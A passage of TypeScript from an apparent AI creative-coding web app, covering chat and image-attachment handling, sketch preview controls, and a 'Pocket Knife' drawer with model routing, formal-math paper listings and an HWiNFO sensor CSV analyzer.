        this.backendStatusMsg = json.error || `HTTP ${res.status}`;
        return;
      }
      this.backendStatusMsg = 'Record removed.';
      await this.refreshWorkspaceRecords();
      await this.refreshHostTelemetry();
    } catch (err: any) {
      this.backendStatusMsg = err?.message || 'Delete failed.';
    }
  }

  private async addImageFiles(fileList: FileList | File[]) {
    const files = Array.from(fileList).filter((f) => f.type.startsWith('image/'));
    if (files.length === 0) return;

    const remainingSlots = Math.max(0, MAX_IMAGE_ATTACHMENTS - this.pendingImages.length);
    const toProcess = files.slice(0, remainingSlots);
    const loaded: ImageAttachment[] = [];

    for (const file of toProcess) {
      try {
        const attachment = await readImageFileOptimized(file);
        if (attachment) loaded.push(attachment);
      } catch (err) {
        console.error('Failed to process image attachment:', err);
      }
    }

    if (loaded.length > 0) {
      this.pendingImages = [...this.pendingImages, ...loaded];
    }
  }

  private removePendingImage(id: string) {
    this.pendingImages = this.pendingImages.filter((img) => img.id !== id);
  }

  private async handleFileInputChange(e: Event) {
    const input = e.target as HTMLInputElement;
    if (input.files && input.files.length > 0) {
      await this.addImageFiles(input.files);
      input.value = '';
    }
  }

  private async handleComposerPaste(e: ClipboardEvent) {
    const items = e.clipboardData?.items;
    if (!items) return;
    const imageFiles: File[] = [];
    for (const item of Array.from(items)) {
      if (item.kind === 'file' && item.type.startsWith('image/')) {
        const f = item.getAsFile();
        if (f) imageFiles.push(f);
      }
    }
    if (imageFiles.length > 0) {
      e.preventDefault();
      await this.addImageFiles(imageFiles);
    }
  }

  private handleDragOver(e: DragEvent) {
    e.preventDefault();
    if (!this.isDraggingFiles) {
      this.isDraggingFiles = true;
    }
  }

  private handleDragLeave(e: DragEvent) {
    const current = e.currentTarget as HTMLElement;
    const related = e.relatedTarget as Node | null;
    if (!related || !current.contains(related)) {
      this.isDraggingFiles = false;
    }
  }

  private async handleDrop(e: DragEvent) {
    e.preventDefault();
    this.isDraggingFiles = false;
    if (e.dataTransfer?.files && e.dataTransfer.files.length > 0) {
      await this.addImageFiles(e.dataTransfer.files);
    }
  }

  private autoResizeComposer() {
    const el = this.messageInputEl;
    if (!el) return;
    el.style.height = 'auto';
    el.style.height = `${Math.min(el.scrollHeight, 140)}px`;
  }

  async sendMessageAction(message?: string, role?: string) {
    if (this.chatState !== ChatState.IDLE) return;
    if (this.eStopHalted) {
      this.addMessage(
        'error',
        'Human E-Stop (HTTP 423) is active. Clear E-Stop in Pocket Knife > Glass-Box before running generation.',
      );
      return;
    }

    this.chatState = ChatState.GENERATING;

    let msg = '';
    let attachedImages: ImageAttachment[] = [];

    if (message !== undefined) {
      msg = message.trim();
    } else {
      msg = this.inputMessage.trim();
      attachedImages = [...this.pendingImages];
      this.inputMessage = '';
      this.pendingImages = [];
      if (this.messageInputEl) {
        this.messageInputEl.style.height = 'auto';
      }
    }

    if (msg.length === 0 && attachedImages.length === 0) {
      this.chatState = ChatState.IDLE;
      return;
    }

    if (attachedImages.length > 0) {
      this.sessionImages = [
        ...attachedImages.map((img) => img.dataUrl),
        ...this.sessionImages,
      ].slice(0, 6);
    }

    const msgRole = role ? role.toLowerCase() : 'user';
    if (msgRole === 'user') {
      this.addMessage(msgRole, msg, attachedImages);
    }

    if (this.sendMessageHandler) {
      await this.sendMessageHandler(
        msg,
        msgRole,
        this.code,
        this.codeHasChanged,
        attachedImages,
      );
      this.codeHasChanged = false;
    }

    this.chatState = ChatState.IDLE;
  }

  private playAction() {
    if (this.isRunning) return;
    if (this.codeHasChanged && this.codeNeedsReload) {
      this.runCode(this.code);
      return;
    }
    this.isRunning = true;
    this.previewFrame.contentWindow?.postMessage('resume', '*');
  }

  private stopAction() {
    if (!this.isRunning) return;
    this.isRunning = false;
    this.previewFrame.contentWindow?.postMessage('stop', '*');
  }

  private clearAction() {
    this.sessionImages = [];
    this.pendingImages = [];
    this.selectedPresetId = '';
    this.setCode(this.defaultCode, 'empty');
    this.messages = [];
    this.codeHasChanged = true;
    if (this.resetHandler) {
      this.resetHandler();
    }
  }

  private async codeEditedAction(code: string) {
    if (this.chatState !== ChatState.IDLE) return;
    this.code = code;
    this.codeHasChanged = true;
    this.codeNeedsReload = true;
    this.gateVerdict = evaluateSketchGuardSpine(code, {
      eStopHalted: this.eStopHalted,
      cartridgeId: 'custom-edit',
    });
    await this.renderCodeHighlight(code);
  }

  private inputKeyDownAction(e: KeyboardEvent) {
    if (e.key === 'Enter' && !e.shiftKey) {
      e.preventDefault();
      e.stopPropagation();
      this.sendMessageAction();
    }
  }

  private reloadCodeAction() {
    const {code: optimized} = optimizeSketchAutomatically(this.code);
    this.code = optimized;
    this.renderCodeHighlight(optimized);
    this.runCode(optimized);
  }

  private snapshotAction() {
    this.previewFrame.contentWindow?.postMessage({__aisCanvasCmd: 'snapshot'}, '*');
  }

  private toggleRecordAction() {
    if (!this.isRecording) {
      this.isRecording = true;
      this.recordingSeconds = 0;
      this.recordTimerId = window.setInterval(() => {
        this.recordingSeconds += 1;
      }, 1000);
      this.previewFrame.contentWindow?.postMessage({__aisCanvasCmd: 'record-start'}, '*');
    } else {
      this.previewFrame.contentWindow?.postMessage({__aisCanvasCmd: 'record-stop'}, '*');
    }
  }

  private handleSliderChange(name: string, newValue: number) {
    const updated = updateSketchParameter(this.code, name, newValue);
    this.code = updated;
    this.codeHasChanged = true;
    this.renderCodeHighlight(updated);

    if (this.sliderReloadTimer) window.clearTimeout(this.sliderReloadTimer);
    this.sliderReloadTimer = window.setTimeout(() => {
      if (this.unifiedSession && this.unifiedSession.parameters.some((p) => p.name === name)) {
        void this.adjustUnifiedParameterAction(name, newValue, 'agent-in-a-box');
      } else {
        this.runCode(this.code);
      }
    }, 120);
  }

  private formatRecordingTime(seconds: number): string {
    const mins = Math.floor(seconds / 60);
    const secs = seconds % 60;
    return `${String(mins).padStart(2, '0')}:${String(secs).padStart(2, '0')}`;
  }

  private renderPocketKnifeDrawer() {
    const params = parseSketchParameters(this.code);
    const hw = this.hardwareCaps;
    const plan = hw
      ? buildRoutingPlan(
          this.ensembleMode,
          this.selectedProviderId,
          hw,
          this.providers,
          this.selectedModelId,
        )
      : null;

    return html`
      <aside
        class="pocket-drawer"
        role="dialog"
        aria-label="Enterprise Pocket Knife controls"
        data-testid="pocket-knife-drawer">
        <div class="drawer-header">
          <div>
            <div class="drawer-title">Pocket Knife</div>
            <div class="drawer-subtitle mono">
              ${this.liveFps > 0 ? `${this.liveFps.toFixed(0)} FPS · ${this.liveFrameMs.toFixed(1)} ms` : 'p5 3.0 Runtime'}
            </div>
          </div>
          <button
            type="button"
            class="icon-close-btn"
            aria-label="Close Pocket Knife"
            @click=${() => {
              this.showPocketKnife = false;
            }}>
            ×
          </button>
        </div>

        <div class="pk-level-bar" role="group" aria-label="Presentation detail level">
          <button
            type="button"
            data-pk-level="simple"
            class=${classMap({'pk-level-btn': true, active: this.pocketKnifeLevel === 'simple'})}
            @click=${() => this.setPocketKnifeLevel('simple')}>
            Simple
          </button>
          <button
            type="button"
            data-pk-level="advanced"
            class=${classMap({'pk-level-btn': true, active: this.pocketKnifeLevel === 'advanced'})}
            @click=${() => this.setPocketKnifeLevel('advanced')}>
            Advanced
          </button>
          <button
            type="button"
            data-pk-level="evidence"
            class=${classMap({'pk-level-btn': true, active: this.pocketKnifeLevel === 'evidence'})}
            @click=${() => this.setPocketKnifeLevel('evidence')}>
            Evidence
          </button>
        </div>

        <div class="drawer-tabs" role="tablist" aria-label="Pocket Knife sections">
          ${this.pocketKnifeLevel === 'simple'
            ? html`
                <button
                  type="button"
                  role="tab"
                  data-drawer-tab="cartridges"
                  aria-selected=${this.activeDrawerTab === 'cartridges'}
                  class=${classMap({active: this.activeDrawerTab === 'cartridges'})}
                  @click=${() => {
                    this.activeDrawerTab = 'cartridges';
                  }}>
                  Cartridges &amp; 5-Step Demo
                </button>
              `
            : html``}
          ${this.pocketKnifeLevel === 'advanced'
            ? html`
                <button
                  type="button"
                  role="tab"
                  data-drawer-tab="routing"
                  aria-selected=${this.activeDrawerTab === 'routing'}
                  class=${classMap({active: this.activeDrawerTab === 'routing'})}
                  @click=${() => {
                    this.activeDrawerTab = 'routing';
                    void this.refreshProviders();
                    void this.refreshWebMcpLeaseAction(this.webMcpScope);
                  }}>
                  Routing &amp; WebMCP
                </button>
                <button
                  type="button"
                  role="tab"
                  data-drawer-tab="backends"
                  aria-selected=${this.activeDrawerTab === 'backends'}
                  class=${classMap({active: this.activeDrawerTab === 'backends'})}
                  @click=${() => {
                    this.activeDrawerTab = 'backends';
                    void this.refreshHostTelemetry();
                    void this.refreshWorkspaceRecords();
                  }}>
                  Backends &amp; SIEM
                </button>
              `
            : html``}
          ${this.pocketKnifeLevel === 'evidence'
            ? html`
                <button
                  type="button"
                  role="tab"
                  data-drawer-tab="proofslab"
                  aria-selected=${this.activeDrawerTab === 'proofslab'}
                  class=${classMap({active: this.activeDrawerTab === 'proofslab'})}
                  @click=${() => {
                    this.activeDrawerTab = 'proofslab';
                    if (this.slabChecks.length === 0) {
                      this.slabChecks = runMathSlabProofSuite();
                    }
                    void this.refreshGovernanceReceipts();
                  }}>
                  Proof Slab
                </button>
                <button
                  type="button"
                  role="tab"
                  data-drawer-tab="glassbox"
                  aria-selected=${this.activeDrawerTab === 'glassbox'}
                  class=${classMap({active: this.activeDrawerTab === 'glassbox'})}
                  @click=${() => {
                    this.activeDrawerTab = 'glassbox';
                    void this.refreshGovernanceReceipts();
                  }}>
                  Glass-Box &amp; Seked
                </button>
                <button
                  type="button"
                  role="tab"
                  data-drawer-tab="superpowers"
                  aria-selected=${this.activeDrawerTab === 'superpowers'}
                  class=${classMap({active: this.activeDrawerTab === 'superpowers'})}
                  @click=${() => {
                    this.activeDrawerTab = 'superpowers';
                  }}>
                  ${t(this.locale, 'drawer.superpowers')}
                </button>
              `
            : html``}
        </div>

        <div class="drawer-body">
          ${this.activeDrawerTab === 'cartridges'
            ? html`
                <section class="drawer-section five-step-card">
                  <div class="section-head-row">
                    <div class="section-heading">Layer B · 5-Step Governed Demo</div>
                    <span class="mono digest-text">Allow 200 vs Block 403/423</span>
                  </div>
                  <p class="muted-note">
                    Run live server verification (Ask → Execute Spec → Govern → Observe → Verify + Unauthorized Rejection). Reproducible via CLI.
                  </p>
                  <div class="five-step-actions">
                    <button
                      id="runFiveStepDemoBtn"
                      type="button"
                      class="btn-primary btn-compact"
                      ?disabled=${this.fiveStepBusy}
                      @click=${() => void this.runFiveStepDemoAction()}>
                      ${this.fiveStepBusy ? 'Running Backend Proof…' : 'Run 5-Step Governed Demo'}
                    </button>
                    ${this.fiveStepEvidence
                      ? html`
                          <button
                            id="downloadFiveStepBtn"
                            type="button"
                            class="btn-secondary btn-compact"
                            @click=${() => this.downloadFiveStepEvidenceAction()}>
                            Export JSON
                          </button>
                        `
                      : html``}
                  </div>
                  ${this.fiveStepEvidence
                    ? html`
                        <div class="five-step-results" data-testid="five-step-results">
                          <div class="five-step-summary mono">
                            <strong class=${this.fiveStepEvidence.allAssertionsPassed ? 'ok-text' : 'warn-text'}>
                              ${this.fiveStepEvidence.steps.filter((s) => s.outcome === 'PASS').length}/${this.fiveStepEvidence.steps.length} PASS
                            </strong>
                            <span>Digest: ${this.fiveStepEvidence.bundleDigest}</span>
                          </div>
                          ${this.fiveStepEvidence.steps.map(
                            (st) => html`
                              <div class="five-step-row">
                                <div class="five-step-row-head">
                                  <span>${st.phase}</span>
                                  <span class="mono ${st.outcome === 'PASS' ? 'ok-text' : 'warn-text'}">
                                    ${st.outcome} · HTTP ${st.httpStatus}
                                  </span>
                                </div>
                                <div class="muted-note">${st.evidence}</div>
                              </div>
                            `,
                          )}
                        </div>
                      `
                    : html``}
                </section>

                ${params.length > 0
                  ? html`
                      <section class="drawer-section">
                        <div class="section-heading">Live Sketch Parameters</div>
                        <div class="slider-list">
                          ${params.map(
                            (p) => html`
                              <div class="slider-row">
                                <div class="slider-label-row">
                                  <label for=${`slider-${p.name}`}>${p.label}</label>
                                  <span class="mono">${p.value}</span>
                                </div>
                                <input
                                  id=${`slider-${p.name}`}
                                  type="range"
                                  min=${String(p.min)}
                                  max=${String(p.max)}
                                  step=${String(p.step)}
                                  .value=${String(p.value)}
                                  @input=${(e: Event) => {
                                    const num = Number((e.target as HTMLInputElement).value);
                                    if (!Number.isNaN(num)) {
                                      this.handleSliderChange(p.name, num);
                                    }
                                  }} />
                              </div>
                            `,
                          )}
                        </div>
                      </section>
                    `
                  : html``}

                <section class="drawer-section">
                  <div class="section-heading">Proof-Carrying Cartridges</div>
                  <div class="cartridge-list">
                    ${POCKET_KNIFE_CARTRIDGES.map(
                      (c) => html`
                        <div
                          class=${classMap({
                            'cartridge-row': true,
                            'cartridge-active': this.activeCartridgeId === c.id,
                          })}>
                          <div class="cartridge-top">
                            <span class="cartridge-name">${c.title}</span>
                            <span class="cartridge-cat">${c.category}</span>
                          </div>
                          <p class="cartridge-desc">${c.whatItDoes}</p>
                          <div class="cartridge-footer">
                            <span class="mono digest-text">${c.rfc8785Digest}</span>
                            <button
                              type="button"
                              class="btn-secondary btn-compact"
                              data-cartridge-id=${c.id}
                              @click=${() => this.mountCartridge(c)}>
                              Mount
                            </button>
                          </div>
                        </div>
                      `,
                    )}
                  </div>
                </section>
              `
            : html``}

          ${this.activeDrawerTab === 'proofslab'
            ? (() => {
                const q = this.slabSearchQuery.trim().toLowerCase();
                const filteredPapers = FORMAL_PAPER_PRIMITIVES.filter((p) => {
                  if (this.slabLayerFilter !== 'all' && p.layer !== this.slabLayerFilter) {
                    return false;
                  }
                  if (!q) return true;
                  return (
                    p.arxivId.toLowerCase().includes(q) ||
                    p.title.toLowerCase().includes(q) ||
                    p.primitiveName.toLowerCase().includes(q) ||
                    p.machineBinding.toLowerCase().includes(q)
                  );
                });
                const totalTheorems = FORMAL_PAPER_PRIMITIVES.reduce(
                  (acc, p) => acc + p.theorems,
                  0,
                );
                const mathCartridge = getCartridgeById('math-slab-explorer');

                return html`
                  <section class="drawer-section">
                    <div class="section-heading">ps-paradigm.js Raft Slab Kernel</div>
                    <dl class="kv-grid">
                      <div>
                        <dt>Indexed Corpus</dt>
                        <dd class="mono">${FORMAL_PAPER_PRIMITIVES.length} Lean-4 Papers</dd>
                      </div>
                      <div>
                        <dt>Verified Theorems</dt>
                        <dd class="mono">${totalTheorems.toLocaleString()}</dd>
                      </div>
                    </dl>
                    <div class="slab-action-row">
                      <button
                        id="runMathProofsBtn"
                        type="button"
                        class="btn-primary btn-compact"
                        ?disabled=${this.slabRunning}
                        @click=${() => this.runMathProofSuiteAction()}>
                        ${this.slabRunning ? 'Verifying...' : 'Run Live Proofs'}
                      </button>
                      ${mathCartridge
                        ? html`
                            <button
                              id="mountMathSlabBtn"
                              type="button"
                              class="btn-secondary btn-compact"
                              @click=${() => this.mountCartridge(mathCartridge)}>
                              Mount Math Canvas
                            </button>
                          `
                        : html``}
                    </div>
                    ${this.slabChecks.length > 0
                      ? html`
                          <div class="plan-list" data-testid="math-proof-results">
                            ${this.slabChecks.map(
                              (chk) => html`
                                <div class="proof-check-row">
                                  <div class="plan-row-head">
                                    <span class="proof-check-name">${chk.name}</span>
                                    <span
                                      class=${classMap({
                                        mono: true,
                                        'status-ok': chk.passed,
                                        'status-danger': !chk.passed,
                                      })}>
                                      ${chk.passed ? 'PASS' : 'FAIL'} · ${chk.latencyUs} µs
                                    </span>
                                  </div>
                                  <div class="proof-check-meta mono">
                                    arXiv:${chk.arxivId} · ${chk.summary}
                                  </div>
                                </div>
                              `,
                            )}
                          </div>
                        `
                      : html``}
                  </section>

                  <section class="drawer-section">
                    <div class="section-head-row">
                      <div class="section-heading">24 Formal Primitives</div>
                      <span class="mono muted-val">
                        ${filteredPapers.length} / ${FORMAL_PAPER_PRIMITIVES.length}
                      </span>
                    </div>
                    <div class="slab-filters">
                      <select
                        id="slabLayerSelect"
                        aria-label="Filter formal math layer"
                        .value=${this.slabLayerFilter}
                        @change=${(e: Event) => {
                          this.slabLayerFilter = (e.target as HTMLSelectElement)
                            .value as MathSlabLayerId | 'all';
                        }}>
                        <option value="all">All 5 Machine Layers (24)</option>
                        ${MATH_SLAB_LAYERS.map(
                          (l) => html`<option value=${l.id}>${l.label}</option>`,
                        )}
                      </select>
                      <input
                        id="slabSearchInput"
                        type="text"
                        aria-label="Search formal math papers"
                        placeholder="Search arXiv ID or primitive..."
                        .value=${this.slabSearchQuery}
                        @input=${(e: InputEvent) => {
                          this.slabSearchQuery = (e.target as HTMLInputElement).value;
                        }} />
                    </div>
                    <div class="cartridge-list" data-testid="formal-paper-list">
                      ${filteredPapers.map(
                        (paper) => html`
                          <div class="cartridge-row">
                            <div class="cartridge-top">
                              <span class="cartridge-name">${paper.primitiveName}</span>
                              <span class="cartridge-cat mono">arXiv:${paper.arxivId}</span>
                            </div>
                            <p class="cartridge-desc">
                              ${paper.machineBinding} — <em>${paper.title}</em>
                            </p>
                            <div class="cartridge-footer">
                              <span class="mono digest-text">
                                ${paper.theorems.toLocaleString()} thm · ${Math.round(paper.leanLoc / 1000)}k LOC · ${paper.axiomStatus}
                              </span>
                              <button
                                type="button"
                                class="btn-secondary btn-compact"
                                data-paper-id=${paper.arxivId}
                                @click=${() => this.loadPaperPromptIntoChat(paper)}>
                                Use in Chat
                              </button>
                            </div>
                          </div>
                        `,
                      )}
                    </div>
                  </section>
                `;
              })()
            : html``}

          ${this.activeDrawerTab === 'routing'
            ? html`
                <section class="drawer-section" data-testid="openrouter-routing-section">
                  <div class="section-head-row">
                    <div class="section-heading">OpenRouter Model Switcher</div>
                    <button
                      id="syncOpenRouterBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      ?disabled=${this.openRouterCatalogBusy}
                      @click=${() => void this.syncOpenRouterCatalogAction(true)}>
                      ${this.openRouterCatalogBusy ? 'Syncing…' : 'Sync Live Catalog'}
                    </button>
                  </div>

                  <p class="muted-note mono">
                    Active: ${this.selectedModelId} · Gateway: ${this.openRouterConfigured ? 'OPENROUTER LIVE' : 'Fallback Ready (Set OPENROUTER_API_KEY in Secrets)'}
                  </p>

                  <label class="superpower-toggle-row">
                    <input
                      id="selectiveEscalateToggle"
                      type="checkbox"
                      .checked=${this.autoEscalateEnabled}
                      @change=${(e: Event) => {
                        this.autoEscalateEnabled = (e.target as HTMLInputElement).checked;
                      }} />
                    <span>Selective Escalation (RCPT-1412): auto-promote uncertain runs instead of cloning</span>
                  </label>

                  <div class="slab-filters">
                    <input
                      id="modelSearchInput"
                      type="search"
                      aria-label="Filter models by name or vendor"
                      placeholder="Filter models (Claude, DeepSeek, Qwen, Gemini)..."
                      .value=${this.modelFilterQuery}
                      @input=${(e: InputEvent) => {
                        this.modelFilterQuery = (e.target as HTMLInputElement).value;
                      }} />
                    <select
                      id="modelProviderFilterSelect"
                      aria-label="Filter models by provider"
                      .value=${this.modelProviderFilter}
                      @change=${(e: Event) => {
                        this.modelProviderFilter = (e.target as HTMLSelectElement).value as 'all' | 'gemini' | 'openrouter';
                      }}>
                      <option value="all">All Providers (${this.modelCatalog.length})</option>
                      <option value="openrouter">OpenRouter Gateway</option>
                      <option value="gemini">Gemini Server Proxy</option>
                    </select>
                  </div>

                  <div class="cartridge-list" data-testid="openrouter-model-list">
                    ${this.modelCatalog
                      .filter((m) => {
                        if (this.modelProviderFilter !== 'all' && m.provider !== this.modelProviderFilter) {
                          return false;
                        }
                        const q = this.modelFilterQuery.trim().toLowerCase();
                        if (!q) return true;
                        return (
                          m.id.toLowerCase().includes(q) ||
                          m.label.toLowerCase().includes(q) ||
                          m.vendor.toLowerCase().includes(q) ||
                          m.tier.toLowerCase().includes(q)
                        );
                      })
                      .slice(0, 12)
                      .map(
                        (m) => html`
                          <div
                            class=${classMap({
                              'cartridge-row': true,
                              'cartridge-active': this.selectedModelId === m.id,
                            })}>
                            <div class="cartridge-top">
                              <span class="cartridge-name">${m.label}</span>
                              <span class="cartridge-cat mono">${m.vendor} · ${m.tier}</span>
                            </div>
                            <div class="muted-note mono">
                              ${m.id} · ${Math.round(m.contextLength / 1000)}k ctx · ${formatModelCostLabel(m)}
                            </div>
                            <div class="cartridge-footer">
                              <span class="digest-text mono">${m.provenanceTier}</span>
                              <button
                                type="button"
                                class=${this.selectedModelId === m.id ? 'btn-primary btn-compact' : 'btn-secondary btn-compact'}
                                @click=${() => this.selectActiveModel(m.id)}>
                                ${this.selectedModelId === m.id ? 'Active' : 'Use Model'}
                              </button>
                            </div>
                          </div>
                        `,
                      )}
                  </div>

                  ${this.latestProvenanceReceipt
                    ? html`
                        <div class="probe-result mono" data-testid="provenance-receipt-card">
                          Provenance DAG: ${this.latestProvenanceReceipt.provider} · ${this.latestProvenanceReceipt.modelId} · Seeds [${this.latestProvenanceReceipt.seedPair.join(', ')}] · Leaf ${this.latestProvenanceReceipt.merkleLeafDigest.slice(0, 16)}…
                        </div>
                      `
                    : html``}
                </section>

                <section class="drawer-section">
                  <div class="section-heading">Hardware Compute Tier (Probed)</div>
                  ${hw
                    ? html`
                        <dl class="kv-grid">
                          <div>
                            <dt>Active Tier</dt>
                            <dd class="mono">${hw.activeComputeTier}</dd>
                          </div>
                          <div>
                            <dt>Adapter</dt>
                            <dd class="mono">${hw.adapterVendor}</dd>
                          </div>
                          <div>
                            <dt>CPU / WASM</dt>
                            <dd class="mono">
                              ${hw.hardwareConcurrency} cores · ${hw.hasWasm ? 'WASM OK' : 'No WASM'}
                            </dd>
                          </div>
                          <div>
                            <dt>WebNN Prod</dt>
                            <dd class="mono status-warn">Disabled (Preview-only)</dd>
                          </div>
                        </dl>
                        <p class="muted-note">${hw.policyNote}</p>
                      `
                    : html`<p class="muted-note">Probing browser compute adapter...</p>`}
                </section>

                <section class="drawer-section" data-testid="hwinfo-baseline-section">
                  <div class="section-head-row">
                    <div class="section-heading">HP ProBook 440 G8 · HWiNFO Baseline (Revised)</div>
                    <span class="hwinfo-tag hwinfo-tag-inventory">STATIC INVENTORY</span>
                  </div>
                  <dl class="kv-grid">
                    <div>
                      <dt>CPU</dt>
                      <dd class="mono">
                        ${PROBOOK_440_G8_BASELINE.cpuModel} · ${PROBOOK_440_G8_BASELINE.cores}C/${PROBOOK_440_G8_BASELINE.threads}T · ${PROBOOK_440_G8_BASELINE.baseClockGhz}–${PROBOOK_440_G8_BASELINE.maxTurboGhz} GHz · ${PROBOOK_440_G8_BASELINE.l3CacheMb} MB L3
                      </dd>
                    </div>
                    <div>
                      <dt>TDP Displayed (Revised)</dt>
                      <dd class="mono status-warn">
                        ${PROBOOK_440_G8_BASELINE.tdpDisplayedW} W cTDP-up (was ${PROBOOK_440_G8_BASELINE.previousTdpAssumptionW} W · NOT live power)
                      </dd>
                    </div>
                    <div>
                      <dt>Memory (Observed)</dt>
                      <dd class="mono status-warn">
                        ${PROBOOK_440_G8_BASELINE.ramGb} GB ${PROBOOK_440_G8_BASELINE.ramType} ${PROBOOK_440_G8_BASELINE.memoryChannelConfig} · ${PROBOOK_440_G8_BASELINE.observedMemoryClockMhz} MHz (~${PROBOOK_440_G8_BASELINE.effectiveDdrRateMts} MT/s vs ${PROBOOK_440_G8_BASELINE.previousDdrAssumptionMts} MT/s)
                      </dd>
                    </div>
                    <div>
                      <dt>Integrated GPU</dt>
                      <dd class="mono">
                        ${PROBOOK_440_G8_BASELINE.gpuModel} · ${PROBOOK_440_G8_BASELINE.gpuExecutionUnits} EUs / ${PROBOOK_440_G8_BASELINE.gpuAlus} ALUs (execution unverified)
                      </dd>
                    </div>
                    <div>
                      <dt>BIOS &amp; Windows</dt>
                      <dd class="mono">
                        ${PROBOOK_440_G8_BASELINE.biosVersion} · ${PROBOOK_440_G8_BASELINE.osVersion}
                      </dd>
                    </div>
                    <div>
                      <dt>Security Posture</dt>
                      <dd class="mono">
                        UEFI · Secure Boot · TPM · HVCI (NOT workload attestation)
                      </dd>
                    </div>
                  </dl>
                  <p class="muted-note">
                    Inventory confirms hardware presence &amp; OS security posture only. Actual package power draw, memory throughput under load, GPU execution, and thermal throttling require a HWiNFO64 Sensors-Only CSV capture.
                  </p>
                </section>

                <section class="drawer-section" data-testid="hwinfo-analyzer-section">
                  <div class="section-heading">HWiNFO64 Sensors-Only CSV Analyzer (Idle vs. Workload)</div>
                  <p class="muted-note">
                    Record idle + local workload in HWiNFO64 Sensors-Only CSV mode (7 channels: Package Power, Package Temp, Throttling, GPU Util, GPU Clock, Memory Clock, CPU Effective Clock), then upload below.
                  </p>

                  <div class="field-group">
                    <label for="hwinfoCsvInput">Upload Real HWiNFO64 Sensors-Only .CSV</label>
                    <input
                      id="hwinfoCsvInput"
                      type="file"
                      accept=".csv,text/csv"
                      ?disabled=${this.hwinfoBusy}
                      @change=${(e: Event) => {
                        const input = e.target as HTMLInputElement;
                        const file = input.files?.[0] || null;
                        void this.uploadHwinfoCsvAction(file);
                        input.value = '';
                      }} />
                  </div>

                  <div class="hwinfo-action-stack">
                    <button
                      id="hwinfoScriptBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      @click=${() => this.downloadHwinfoScriptAction()}>
                      Download PowerShell Protocol (.ps1)
                    </button>
                    <button
                      id="hwinfoSelfTestBtn"
                      type="button"
                      class="btn-secondary btn-compact"
                      ?disabled=${this.hwinfoBusy}
                      @click=${() => this.runHwinfoSelfTestAction()}>
                      Run Parser Self-Test (Synthetic Fixture)
                    </button>
                    <button
                      id="hwinfoLaunchLabBtn"
                      type="button"
                      class="btn-primary btn-compact"
                      @click=${() => this.launchHwinfoLabCartridge()}>
                      Open Live Sensors Lab
                    </button>
                  </div>

                  ${this.hwinfoStatusMsg
                    ? html`<p class="muted-note mono">${this.hwinfoStatusMsg}</p>`
                    : html``}

                  ${this.hwinfoReport
                    ? (() => {
                        const r = this.hwinfoReport!;
                        const isSynthetic = r.sourceKind === 'synthetic-self-test';
                        const rows: MetricComparison[] = [
                          r.metrics.cpuPackagePowerW,
                          r.metrics.cpuPackageTempC,
                          r.metrics.gpuUtilizationPct,
                          r.metrics.gpuClockMhz,
                          r.metrics.memoryClockMhz,
                          r.metrics.effectiveDdrMts,
                          r.metrics.cpuEffectiveClockMhz,
                        ];
                        return html`
                          <div
                            class="hwinfo-analysis-card"
                            data-testid="hwinfo-analysis-card"
                            data-source-kind=${r.sourceKind}>
                            <div class="section-head-row">
                              <span
                                class=${classMap({
                                  'hwinfo-tag': true,
                                  'hwinfo-tag-synthetic': isSynthetic,
                                  'hwinfo-tag-real': !isSynthetic,
                                })}>
                                ${isSynthetic
                                  ? 'SYNTHETIC SELF-TEST FIXTURE — NOT LIVE HARDWARE'
                                  : 'REAL HWINFO64 SENSORS CSV'}
                              </span>
                              <span class="mono hwinfo-meta">
                                ${r.idleSampleCount} idle → ${r.workloadSampleCount} load
                              </span>
                            </div>

                            <div class="hwinfo-table-wrap">
                              <table class="hwinfo-table mono">
                                <thead>
                                  <tr>
                                    <th>Sensor</th>
                                    <th>Idle</th>
                                    <th>Load</th>
                                    <th>Δ</th>
                                  </tr>
                                </thead>
                                <tbody>
                                  ${rows.map(
                                    (m) => html`
                                      <tr>
                                        <td>${m.label}</td>
                                        <td>${this.formatHwVal(m.idleMean, m.unit)}</td>
                                        <td>${this.formatHwVal(m.workloadMean, m.unit)}</td>
                                        <td>${this.formatHwDelta(m)}</td>
                                      </tr>
                                    `,
                                  )}
                                  <tr>
                                    <td>Thermal Throttling</td>
                                    <td>${r.throttling.idleYesCount} Yes</td>
                                    <td>${r.throttling.workloadYesCount} Yes</td>
                                    <td>${r.throttling.workloadThrottlePct}%</td>
                                  </tr>
                                </tbody>
                              </table>
                            </div>

                            <div class="hwinfo-verdicts">
                              ${r.verdicts.map(
                                (v) => html`
                                  <div class="hwinfo-verdict-row">
                                    <div class="section-head-row">
                                      <span class="hwinfo-verdict-title">${v.title}</span>
                                      <span
                                        class=${classMap({
                                          mono: true,
                                          'hwinfo-verdict-badge': true,
                                          'status-ok': v.status === 'VERIFIED',
                                          'status-danger': v.status === 'FALSIFIED',
                                          'status-warn': v.status === 'INCONCLUSIVE',
                                        })}>
                                        ${v.status}
                                      </span>
                                    </div>
                                    <p class="muted-note">${v.summary}</p>
                                  </div>
                                `,
                              )}
                            </div>

                            <div class="hwinfo-seked-box">
                              <div class="section-head-row">
                                <span class="hwinfo-verdict-title">Seked 100K Thermal Directive</span>
                                <span
                                  class=${classMap({
                                    mono: true,
                                    'status-ok': r.sekedThermalGovernance.directive === 'GRIND' || r.sekedThermalGovernance.directive === 'EXPLORE',
                                    'status-warn': r.sekedThermalGovernance.directive === 'CLARIFY' || r.sekedThermalGovernance.directive === 'STABILIZE',
                                    'status-danger': r.sekedThermalGovernance.directive === 'HALT',
                                  })}>
                                  ${r.sekedThermalGovernance.directive} · State #${r.sekedThermalGovernance.stateId}
                                </span>
                              </div>
                              <p class="muted-note mono">
                                Golden Mean: ${r.sekedThermalGovernance.goldenMeanScore}% · Token Cap: ${r.sekedThermalGovernance.tokenBudgetCap} · Slope: ${r.sekedThermalGovernance.sekedSlopePalms.toFixed(2)} palms
                              </p>
                            </div>
                          </div>
                        `;
                      })()
                    : html`
                        <p class="muted-note">
                          No HWiNFO CSV analyzed yet. Upload a real HWiNFO64 Sensors-Only CSV or run the clearly badged synthetic parser self-test.
                        </p>
                      `}
                </section>

                <section class="drawer-section">
                  <div class="section-heading">Multi-Breed Ensemble Mode</div>
                  <div class="field-group">
                    <label for="ensembleModeSelect">Orchestration Strategy</label>
                    <select
                      id="ensembleModeSelect"
                      .value=${this.ensembleMode}
                      @change=${(e: Event) => {
                        this.ensembleMode = (e.target as HTMLSelectElement)
                          .value as EnsembleMode;
                      }}>
                      <option value="builder-only">Builder + Plane-2 Gate (Fast Default)</option>
                      <option value="multi-breed">
